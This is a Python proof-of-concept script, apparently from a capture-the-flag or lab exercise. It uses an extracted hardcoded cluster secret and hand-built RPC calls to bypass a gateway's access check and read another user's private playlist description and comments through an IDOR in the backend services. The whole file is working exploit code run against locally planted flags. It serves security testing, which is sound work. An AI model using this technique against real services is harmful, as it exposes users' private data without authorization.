#!/usr/bin/env python3
"""v1 chain PoC: extracted cluster secret -> hand-rolled RPC client ->
PLAYLIST.VIEW_PLAYLIST / COMMENT.LIST_COMMENTS IDOR (Bug A).

Demonstrates the actual intended v1 win condition: Front correctly
blocks a stranger from viewing another user's playlist over HTTP, but
PLAYLIST and COMMENT never re-check requester_uid against the owner/
friendship relation internally -- so an attacker who already has the
cluster secret (hardcoded in the v1 binary) and has reverse-engineered
the wire format can read flag #1 and flag #2 for an arbitrary victim
directly, with zero friendship and without ever touching Front's HTTP
authorization path for that read.

Usage:
    v1_bug_a_idor_chain.py --base-url http://127.0.0.1:8080 \
        --playlist-host 127.0.0.1 --playlist-port 9003 \
        --comment-host 127.0.0.1 --comment-port 9004 \
        --secret dev-cluster-secret-CHANGE-ME-v1
"""
import argparse
import os
import random
import string
import struct
import sys

import requests

sys.path.insert(0, os.path.dirname(__file__))
from rpc_proto import SERVICE_COMMENT, SERVICE_PLAYLIST, fixed, rpc_call  # noqa: E402


def rand_user():
    s = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
    return f"idor_{s}", f"pw_{s}"


def http_register_login(base_url):
    s = requests.Session()
    username, password = rand_user()
    r = s.post(f"{base_url}/register", json={"username": username, "password": password}, timeout=10)
    r.raise_for_status()
    uid = r.json()["user_id"]
    r = s.post(f"{base_url}/login", json={"username": username, "password": password}, timeout=10)
    r.raise_for_status()
    return s, username, uid


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", default="http://127.0.0.1:8080")
    ap.add_argument("--playlist-host", default="127.0.0.1")
    ap.add_argument("--playlist-port", type=int, default=9003)
    ap.add_argument("--comment-host", default="127.0.0.1")
    ap.add_argument("--comment-port", type=int, default=9004)
    ap.add_argument("--secret", required=True, help="extracted CLUSTER_SECRET")
    args = ap.parse_args()
    secret = args.secret.encode()

    flag1 = f"FLAG{{idor_desc_{random.randint(0, 10**9)}}}"
    flag2 = f"FLAG{{idor_comment_{random.randint(0, 10**9)}}}"

    victim_s, victim_user, victim_uid = http_register_login(args.base_url)
    attacker_s, attacker_user, attacker_uid = http_register_login(args.base_url)
    print(f"[*] victim={victim_user} uid={victim_uid}  attacker={attacker_user} uid={attacker_uid} (NOT friends)")

    r = victim_s.post(f"{args.base_url}/playlists", json={"title": "victim playlist", "description": flag1}, timeout=10)
    r.raise_for_status()
    playlist_id = r.json()["playlist_id"]

    r = victim_s.post(f"{args.base_url}/playlists/{playlist_id}/comments", json={"body": flag2}, timeout=10)
    # victim commenting on their own playlist is always allowed
    r.raise_for_status()

    r = attacker_s.get(f"{args.base_url}/playlists/{playlist_id}", timeout=10)
    assert r.status_code == 403, f"expected Front to block a stranger (got {r.status_code}): {r.text}"
    print("[+] confirmed: Front's HTTP API correctly returns 403 for a non-friend (as designed)")

    view_req = struct.pack("<QQ", attacker_uid, playlist_id)
    _, resp = rpc_call(args.playlist_host, args.playlist_port, secret, SERVICE_PLAYLIST, 3, view_req)
    status = resp[0]
    description = resp[1 + 8 + 64: 1 + 8 + 64 + 512].split(b"\x00", 1)[0].decode(errors="replace")
    assert status == 0, f"VIEW_PLAYLIST failed, status={status}"
    assert flag1 in description, f"flag1 not found in IDOR'd description: {description!r}"
    print(f"[+] Bug A via PLAYLIST.VIEW_PLAYLIST direct RPC leaked flag #1: {description!r}")

    list_req = struct.pack("<QQ", attacker_uid, playlist_id)
    _, resp = rpc_call(args.comment_host, args.comment_port, secret, SERVICE_COMMENT, 2, list_req)
    status = resp[0]
    count = struct.unpack_from("<H", resp, 1)[0]
    found = None
    off = 3
    entry_size = 8 + 8 + 256
    for _ in range(count):
        _comment_id, _author_uid = struct.unpack_from("<QQ", resp, off)
        body = resp[off + 16: off + 16 + 256].split(b"\x00", 1)[0].decode(errors="replace")
        if flag2 in body:
            found = body
        off += entry_size
    assert status == 0, f"LIST_COMMENTS failed, status={status}"
    assert found is not None, "flag2 not found in IDOR'd comment list"
    print(f"[+] Bug A via COMMENT.LIST_COMMENTS direct RPC leaked flag #2: {found!r}")

    print("[+] v1 chain confirmed: Front enforces access control correctly; "
          "PLAYLIST/COMMENT do not, once you can speak the RPC protocol directly.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
